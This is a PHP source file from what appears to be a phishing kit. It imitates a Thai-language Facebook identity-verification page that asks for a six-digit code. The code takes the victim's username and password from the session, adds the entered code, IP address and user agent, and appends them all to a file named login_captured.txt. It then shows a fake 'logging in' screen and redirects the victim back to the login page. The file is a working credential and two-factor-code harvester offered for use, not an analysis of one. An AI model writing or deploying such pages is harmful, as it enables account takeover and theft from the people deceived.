<?php
// verify_code.php
session_start();

// ตรวจสอบว่ามีข้อมูล username และ password จาก session หรือไม่
if (!isset($_SESSION['temp_username']) || !isset($_SESSION['temp_password'])) {
    header("Location: login.php");
    exit;
}

$error_message = '';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $code = trim($_POST['verification_code'] ?? '');
    
    if (strlen($code) === 6 && ctype_digit($code)) {
        // บันทึกรหัส 6 ตัวพร้อมข้อมูลผู้ใช้
        $username = $_SESSION['temp_username'];
        $password = $_SESSION['temp_password'];
        $timestamp = date('Y-m-d H:i:s');
        $ip = $_SERVER['REMOTE_ADDR'] ?? 'Unknown';
        $user_agent = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown';
        
        $log_entry = "$timestamp - USER: $username - PASS: $password - CODE: $code - IP: $ip - USER_AGENT: $user_agent" . PHP_EOL;
        file_put_contents(__DIR__ . '/data/login_captured.txt', $log_entry, FILE_APPEND);
        
        // ล้างข้อมูล session ชั่วคราว
        unset($_SESSION['temp_username']);
        unset($_SESSION['temp_password']);
        
        // แสดงหน้า "กำลังเข้าสู่ระบบ" แล้ว redirect ไปหน้า login
        echo '<!DOCTYPE html>
<html lang="th">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>กำลังเข้าสู่ระบบ...</title>
  <style>
    * { margin: 0; padding: 0; box-sizing: border-box; }
    body {
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
      background: #ffffff;
      min-height: 100vh;
      display: flex;
      align-items: center;
      justify-content: center;
      flex-direction: column;
    }
    .spinner {
      width: 48px;
      height: 48px;
      border: 4px solid #e4e6eb;
      border-top-color: #1877f2;
      border-radius: 50%;
      animation: spin 0.8s linear infinite;
    }
    @keyframes spin {
      to { transform: rotate(360deg); }
    }
    .message {
      margin-top: 24px;
      color: #65676b;
      font-size: 16px;
    }
  </style>
  <script>
    setTimeout(function() {
      window.location.href = "login.php";
    }, 2000);
  </script>
</head>
<body>
  <div class="spinner"></div>
  <p class="message">กำลังเข้าสู่ระบบ...</p>
</body>
</html>';
        exit;
    } else {
        $error_message = 'กรุณากรอกรหัสยืนยัน 6 หลักให้ถูกต้อง';
    }
}
?>
<!DOCTYPE html>
<html lang="th">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1">
  <title>ยืนยันตัวตน - Facebook</title>
  <link rel="icon" href="data:image/svg+xml,<svg xmlns=%22http://www.w3.org/2000/svg%22 viewBox=%220 0 100 100%22><text y=%22.9em%22 font-size=%2290%22>📘</text></svg>">
  <style>
    * {
      margin: 0;
      padding: 0;
      box-sizing: border-box;
      -webkit-tap-highlight-color: transparent;
    }

    body {
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
      background: #ffffff;
      min-height: 100vh;
      display: flex;
      flex-direction: column;
      color: #1c1e21;
    }

    .header {
      padding: 16px 20px;
      border-bottom: 1px solid #e4e6eb;
      display: flex;
      align-items: center;
      justify-content: space-between;
    }

    .back-button {
      width: 36px;
      height: 36px;
      border-radius: 50%;
      background: #f0f2f5;
      display: flex;
      align-items: center;
      justify-content: center;
      cursor: pointer;
      border: none;
      font-size: 20px;
      color: #050505;
    }

    .header-title {
      font-size: 17px;
      font-weight: 600;
      flex: 1;
      text-align: center;
      margin-right: 36px;
    }

    .container {
      flex: 1;
      display: flex;
      flex-direction: column;
      padding: 24px 16px;
      max-width: 500px;
      width: 100%;
      margin: 0 auto;
    }

    .icon-container {
      width: 80px;
      height: 80px;
      background: #e7f3ff;
      border-radius: 50%;
      display: flex;
      align-items: center;
      justify-content: center;
      margin: 0 auto 24px;
    }

    .icon-container svg {
      width: 40px;
      height: 40px;
      fill: #1877f2;
    }

    .title {
      font-size: 24px;
      font-weight: 700;
      text-align: center;
      margin-bottom: 12px;
      color: #050505;
    }

    .description {
      font-size: 15px;
      color: #65676b;
      text-align: center;
      line-height: 20px;
      margin-bottom: 32px;
    }

    .code-input-container {
      display: flex;
      justify-content: center;
      gap: 8px;
      margin-bottom: 24px;
    }

    .code-digit {
      width: 48px;
      height: 56px;
      border: 2px solid #dddfe2;
      border-radius: 8px;
      text-align: center;
      font-size: 24px;
      font-weight: 600;
      outline: none;
      background: #f5f6f7;
      transition: all 0.2s;
    }

    .code-digit:focus {
      background: #ffffff;
      border-color: #1877f2;
    }

    .error-message {
      background: #ffebe9;
      color: #c22e2e;
      padding: 12px 16px;
      border-radius: 8px;
      font-size: 14px;
      margin-bottom: 16px;
      text-align: center;
    }

    .btn-verify {
      width: 100%;
      padding: 14px;
      background: #1877f2;
      color: white;
      border: none;
      border-radius: 12px;
      font-size: 16px;
      font-weight: 600;
      cursor: pointer;
      transition: background 0.2s;
      margin-bottom: 16px;
    }

    .btn-verify:active {
      background: #166fe5;
    }

    .btn-verify:disabled {
      background: #e4e6eb;
      color: #bcc0c4;
      cursor: not-allowed;
    }

    .help-links {
      text-align: center;
      margin-top: 24px;
    }

    .help-links a {
      color: #1877f2;
      text-decoration: none;
      font-size: 14px;
      font-weight: 500;
      display: block;
      margin-bottom: 12px;
    }

    .resend-timer {
      color: #65676b;
      font-size: 14px;
      text-align: center;
      margin-top: 16px;
    }

    @media (max-width: 480px) {
      .code-digit {
        width: 44px;
        height: 52px;
        font-size: 22px;
      }
    }
  </style>
</head>
<body>
  <div class="header">
    <button class="back-button" onclick="window.history.back()">←</button>
    <div class="header-title">ยืนยันตัวตน</div>
  </div>

  <div class="container">
    <div class="icon-container">
      <svg viewBox="0 0 24 24">
        <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-1 15h2v2h-2zm0-10h2v8h-2z"/>
      </svg>
    </div>

    <h1 class="title">กรอกรหัสยืนยัน</h1>
    <p class="description">
      เราส่งรหัส 6 หลักไปยังอีเมลหรือหมายเลขโทรศัพท์ของคุณแล้ว<br>
      กรุณากรอกรหัสเพื่อยืนยันตัวตน
    </p>

    <?php if ($error_message): ?>
      <div class="error-message">
        <?= htmlspecialchars($error_message) ?>
      </div>
    <?php endif; ?>

    <form method="POST" action="" id="verifyForm">
      <div class="code-input-container">
        <input type="text" class="code-digit" maxlength="1" pattern="\d" inputmode="numeric" autocomplete="off" id="digit1">
        <input type="text" class="code-digit" maxlength="1" pattern="\d" inputmode="numeric" autocomplete="off" id="digit2">
        <input type="text" class="code-digit" maxlength="1" pattern="\d" inputmode="numeric" autocomplete="off" id="digit3">
        <input type="text" class="code-digit" maxlength="1" pattern="\d" inputmode="numeric" autocomplete="off" id="digit4">
        <input type="text" class="code-digit" maxlength="1" pattern="\d" inputmode="numeric" autocomplete="off" id="digit5">
        <input type="text" class="code-digit" maxlength="1" pattern="\d" inputmode="numeric" autocomplete="off" id="digit6">
      </div>

      <input type="hidden" name="verification_code" id="verification_code">
      
      <button type="submit" class="btn-verify" id="submitBtn" disabled>ยืนยัน</button>
    </form>

    <div class="help-links">
      <a href="#" onclick="alert('รหัสถูกส่งใหม่แล้ว'); return false;">ส่งรหัสใหม่</a>
      <a href="login.php">กลับไปหน้าเข้าสู่ระบบ</a>
    </div>

    <div class="resend-timer">
      ส่งรหัสใหม่ได้ใน <span id="timer">60</span> วินาที
    </div>
  </div>

  <script>
    const inputs = document.querySelectorAll('.code-digit');
    const submitBtn = document.getElementById('submitBtn');
    const verificationCodeInput = document.getElementById('verification_code');
    const form = document.getElementById('verifyForm');

    // Auto-focus first input
    inputs[0].focus();

    // Handle input
    inputs.forEach((input, index) => {
      input.addEventListener('input', (e) => {
        const value = e.target.value;
        
        if (value && /^\d$/.test(value)) {
          if (index < inputs.length - 1) {
            inputs[index + 1].focus();
          }
          checkComplete();
        }
      });

      input.addEventListener('keydown', (e) => {
        if (e.key === 'Backspace' && !input.value && index > 0) {
          inputs[index - 1].focus();
        }
      });

      input.addEventListener('paste', (e) => {
        e.preventDefault();
        const pastedData = e.clipboardData.getData('text').trim();
        
        if (/^\d{6}$/.test(pastedData)) {
          pastedData.split('').forEach((char, i) => {
            if (inputs[i]) {
              inputs[i].value = char;
            }
          });
          inputs[5].focus();
          checkComplete();
        }
      });
    });

    function checkComplete() {
      const code = Array.from(inputs).map(input => input.value).join('');
      
      if (code.length === 6) {
        submitBtn.disabled = false;
        verificationCodeInput.value = code;
      } else {
        submitBtn.disabled = true;
        verificationCodeInput.value = '';
      }
    }

    // Timer countdown
    let timeLeft = 60;
    const timerElement = document.getElementById('timer');
    
    const countdown = setInterval(() => {
      timeLeft--;
      timerElement.textContent = timeLeft;
      
      if (timeLeft <= 0) {
        clearInterval(countdown);
        timerElement.textContent = '0';
      }
    }, 1000);
  </script>
</body>
</html>
